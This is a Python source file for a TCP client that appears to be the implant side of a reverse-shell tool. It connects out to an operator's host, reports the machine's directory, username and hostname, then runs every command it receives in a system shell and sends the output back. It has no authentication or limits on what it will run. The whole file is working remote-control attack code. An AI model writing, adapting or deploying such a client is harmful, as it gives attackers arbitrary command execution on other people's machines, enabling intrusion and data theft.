from .TCPParent import *
from .Constants import *
import socket
import subprocess
import json
import sys
import os
from colorama import Fore, init
init(autoreset=True)


__all__ = ['TCPClient']




class TCPClient(TCPParent):
    def __init__(self, IP: str, PORT: int) -> None:
        super().__init__(IP, PORT)
        self.__IP = IP
        self.__PORT = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")

    def listen(self) -> None:
        try:
            self.__socket.connect((self.__IP, self.__PORT))
            current_dir = os.getcwd()
            username = os.getlogin()
            hostname = socket.gethostname()

            json_data = json.dumps({
                "pwd": current_dir,
                "username": username,
                "hostname": hostname
            })

            self.__socket.send(f"x-t{json_data}".encode())
            sys.stdout.write(generalPrint(
                "*",
                "Connection Successful",
                f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}"""
            ))

            self.__handleCommand()
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError"
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError"
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError"
            )
        except Exception as e:
            self.__printErrorAndExit(
                f"{e}",
                "Unhandled Error"
            )

    def __handleCommand(self):
        while True:
            response = self.read(self.__socket)
            if response:
                if response.strip().startswith("!"):
                    response = response.lstrip().removeprefix("!")

                if response.lower().strip() in INTERNALCOMMAND:
                    self.__handleInternalCommand(response)
                    continue
                self.styled_print(
                    f"{Fore.CYAN}{response}",
                    "Command Received ->",
                    "okay",
                    1
                )
                self.__handleClientCommand(response)

    def __handleInternalCommand(self, response: str):
        if response.lower() == 'exit':
            self.send("x-exited")
            self.close()
            print(self.endingStatement)
            sys.exit(0)

        if response.lower() == 'clean':
            self.terminalClean("clean")
            self.send("Terminal Buffer Cleared\n")

    def __handleClientCommand(self, response: str):
        if response.startswith("cd") and (response.replace("cd", "").strip() != ''):
            try:
                os.chdir(response.replace("cd", "").strip())
                self.send(os.getcwd())
            except Exception as e:
                self.send(f"x-error{Fore.LIGHTRED_EX}{e}")
            return
        process = subprocess.Popen(
            response, shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()
        if output != b'':
            self.send(output.decode())
        elif error != b'':
            self.send(f"{Fore.LIGHTRED_EX}{error.decode()}")
        else:
            self.send(
                f"{Fore.WHITE}[+] {Fore.GREEN}Execution Successful: {Fore.LIGHTGREEN_EX}Command returns None\n")

    def close(self) -> None:
        try:
            self.__socket.close()
        except OSError:
            ...

    def send(self, message: str, printSuccess: bool = False) -> bool:
        status = super().send(self.__socket, message, printSuccess)
        if status:
            self.styled_print(
                f"{Fore.CYAN}\n{message}",
                "Response Sent",
                "okay",
                1
            )
            return True
        self.styled_print(
            f"{Fore.CYAN}Failed to send response back.",
            "Response Failed ->",
            "error",
            1
        )
        return False

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
